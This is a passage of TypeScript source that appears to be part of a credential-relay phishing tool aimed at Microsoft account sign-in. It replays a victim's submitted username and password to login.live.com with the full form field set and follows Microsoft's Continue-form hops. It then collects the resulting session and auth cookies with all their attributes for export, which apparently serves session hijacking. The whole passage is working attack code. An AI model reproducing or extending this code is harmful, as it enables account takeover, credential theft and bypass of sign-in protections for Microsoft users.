  const params = new URLSearchParams(cfg.rawQueryString || "");
  if (!params.has("mkt")) params.set("mkt", "EN-US");
  if (flow.contextid && !params.has("contextid")) {
    params.set("contextid", flow.contextid);
  }
  if (flow.opid && !params.has("opid")) params.set("opid", flow.opid);
  if (flow.uaid && !params.has("uaid")) params.set("uaid", flow.uaid);
  if (!params.has("pid")) params.set("pid", "0");
  return `${POST_PASSWORD}?${params.toString()}`;
}

function resolveUrl(url: string): string {
  if (/^https?:\/\//i.test(url)) return url;
  if (url.startsWith("//")) return `https:${url}`;
  if (url.startsWith("/")) return `${LOGIN_HOST}${url}`;
  return `${LOGIN_HOST}/${url}`;
}

/* Microsoft answers a post it cannot process with a JS-required
   Continue page: <noscript>JavaScript required to sign in</noscript>
   plus a form named fmHF that DoSubmit() submits. Parse that form the
   way the page's JavaScript would: action, method, and every named
   input value. */
type ContinueForm = {
  action: string;
  method: "GET" | "POST";
  fields: Record<string, string>;
};

function parseContinueForm(html: string): ContinueForm | null {
  if (!html || !/fmHF/i.test(html)) return null;
  const formTag =
    html.match(/<form[^>]*\bname\s*=\s*["']fmHF["'][^>]*>/i)?.[0] ??
    html.match(/<form[^>]*>/i)?.[0];
  if (!formTag) return null;
  const action = (formTag.match(/\baction\s*=\s*["']([^"']*)["']/i)?.[1] ?? "")
    .replace(/&amp;/g, "&")
    .trim();
  if (!action) return null;
  const method = /method\s*=\s*["']get["']/i.test(formTag) ? "GET" : "POST";
  const start = html.indexOf(formTag);
  const end = html.indexOf("</form>", start);
  const section =
    start >= 0 ? html.slice(start, end > start ? end : start + 4000) : "";
  const fields: Record<string, string> = {};
  const inputRe = /<input\b[^>]*>/gi;
  let m: RegExpExecArray | null;
  while ((m = inputRe.exec(section))) {
    const name = m[0].match(/\bname\s*=\s*["']([^"']*)["']/i)?.[1];
    if (!name) continue;
    const value = (m[0].match(/\bvalue\s*=\s*["']([^"']*)["']/i)?.[1] ?? "")
      .replace(/&amp;/g, "&")
      .replace(/&quot;/g, '"')
      .replace(/&#39;/g, "'");
    fields[name] = value;
  }
  if (!Object.keys(fields).length) return null;
  return { action, method, fields };
}

function buildFollowRequest(follow: ContinueForm): {
  url: string;
  method: "GET" | "POST";
  body?: string;
} {
  const url = resolveUrl(follow.action);
  if (follow.method === "GET") {
    const u = new URL(url);
    for (const [k, v] of Object.entries(follow.fields)) u.searchParams.set(k, v);
    return { url: u.toString(), method: "GET" };
  }
  const params = new URLSearchParams();
  for (const [k, v] of Object.entries(follow.fields)) params.set(k, v);
  return { url, method: "POST", body: params.toString() };
}

/* Step 3: post the password exactly the way the live form does (Rk in
   the fluent bundle): field set from the builder, target from the page
   config urlPost. If Microsoft answers with its JS-required Continue
   form (fmHF), parse it and submit the way DoSubmit() would, up to two
   hops, then judge the final response. Success means Microsoft
   Set-Cookie'd a session cookie or redirected to a wsignin1.0 location.
   The harvest keeps every Set-Cookie attribute in export shape. */
export async function submitPassword(
  flow: RelayFlowState,
  identifier: string,
  password: string,
): Promise<
  RelayResult & {
    msCookies: HarvestedCookie[];
    errorCode?: string | null;
  }
> {
  const cfg = flow.config;
  const flowTokenValue = flow.flowToken ?? flow.ppft;
  /* Vj.rememberPwd when the page config opts into KMSI, else
     Vj.nothingChecked. Drives LoginOptions and i13 together. */
  const isKmsi = cfg.defaultLoginOptions === 1;
  const login = identifier.trim().toLowerCase();
  const loginfmt = identifier.trim();

  /* Rk field set, in builder order. Every value comes from the page
     config captured at bootstrap or from the flow state. */
  const body = new URLSearchParams();
  body.set("ps", "2"); // paginated state: password view (es)
  body.set("psRNGCDefaultType", cfg.rngcDefaultType);
  body.set("psRNGCEntropy", cfg.rngcEntropy);
  body.set("psRNGCSLK", cfg.rngcSessionIdentifier);
  body.set("canary", cfg.canary);
  body.set("ctx", cfg.ctx);
  body.set("hpgrequestid", "");
  body.set(cfg.flowTokenName || "PPFT", flowTokenValue);
  body.set("PPSX", cfg.randomBlob);
  body.set("NewUser", "1");
  body.set("FoundMSAs", cfg.foundMsas);
  body.set("fspost", cfg.forceSignin ? "1" : "0");
  body.set("i21", "0");
  body.set("CookieDisclosure", cfg.showCookieBanner ? "1" : "0");
  body.set("IsFidoSupported", cfg.isFidoSupported ? "1" : "0");
  body.set("isSignupPost", "0");
  body.set("isRecoveryAttemptPost", "0");
  body.set("i13", isKmsi ? "1" : "0");
  body.set("login", login);
  body.set("loginfmt", loginfmt);
  body.set("type", "11"); // postType: password (tF.password)
  body.set("LoginOptions", isKmsi ? "1" : "3");
  body.set("lrt", "");
  body.set("lrtPartition", "");
  body.set("hisRegion", "");
  body.set("hisScaleUnit", "");
  body.set("cpr", "0");
  body.set("passwd", password);

  const target = passwordPostUrl(flow);
  const beforeNames = new Set(flow.jar.cookies.keys());

  let res: Response;
  try {
    res = await fetch(target, {
      method: "POST",
      headers: baseHeaders(flow.jar, {
        "content-type": "application/x-www-form-urlencoded",
        referer: flow.referer,
      }),
      body: body.toString(),
      redirect: "manual",
      cache: "no-store",
      signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
    });
  } catch (error) {
    return {
      ok: false,
      error: `post_password_network: ${String(error)}`,
      status: null,
      msCookies: [],
    };
  }

  const newSetCookies = res.headers.getSetCookie();
  absorbSetCookie(flow.jar, newSetCookies, LOGIN_HOSTNAME, "login.live.com");

  let text = "";
  try {
    text = await res.text();
  } catch {
    text = "";
  }

  /* Safety net: when the first post still lands on the Continue form,
     follow it the way DoSubmit() would, up to two hops, then judge the
     final response. */
  let currentRes = res;
  let currentUrl = target;
  let currentText = text;
  let location = res.headers.get("location") ?? "";
  for (let hop = 0; hop < 2; hop++) {
    if (sessionNames(flow).length > 0 || /wsignin1\.0/i.test(location)) break;
    const follow = parseContinueForm(currentText);
    if (!follow) break;
    const followReq = buildFollowRequest(follow);
    try {
      const followRes = await fetch(followReq.url, {
        method: followReq.method,
        headers: baseHeaders(flow.jar, {
          ...(followReq.method === "POST"
            ? { "content-type": "application/x-www-form-urlencoded" }
            : {}),
          referer: currentUrl,
        }),
        body: followReq.body,
        redirect: "manual",
        cache: "no-store",
        signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
      });
      absorbSetCookie(flow.jar, followRes.headers.getSetCookie(), LOGIN_HOSTNAME, "login.live.com");
      currentRes = followRes;
      currentUrl = followReq.url;
      location = followRes.headers.get("location") ?? "";
      try {
        currentText = await followRes.text();
      } catch {
        currentText = "";
      }
    } catch {
      break;
    }
  }

  const harvested: HarvestedCookie[] = [];
  for (const [name] of flow.jar.cookies) {
    if (!beforeNames.has(name) || /session|auth|token/i.test(name)) {
      const meta = flow.jar.meta.get(name);
      if (meta) harvested.push(meta);
    }
  }

  const sessionCookieNames = sessionNames(flow);
  const signedIn =
    sessionCookieNames.length > 0 || /wsignin1\.0/i.test(location);

  const detail = {
    ...summarizeResponse(currentRes),
    initialStatus: res.status,
    newCookieNames: newSetCookies.length
      ? newSetCookies.map((header) => header.split(";")[0].split("=")[0])
      : [],
    sessionCookieNames,
  };

  if (signedIn) {
    return { ok: true, flow, msCookies: harvested, detail };
  }

  /* Failure path: parse the error code Microsoft returns in the body.
     bodyPreview is wide enough to capture the Continue form when that
     is what came back, so the next failure is diagnosable from the
     security log alone. */
  const errorCode =
    currentText.match(/"ErrorCode"\s*:\s*"([^"]+)"/i)?.[1] ??
    currentText.match(/srfErrCode=([^&"']+)/i)?.[1] ??
    currentText.match(/name="ErrorCode"\s+value="([^"]+)"/i)?.[1] ??
    null;
  return {
    ok: false,
    error: `post_password_rejected_${errorCode ?? currentRes.status}`,
    status: currentRes.status,
    msCookies: harvested,
    errorCode,
    detail: { ...detail, bodyPreview: currentText.slice(0, 4000) },
  };
}
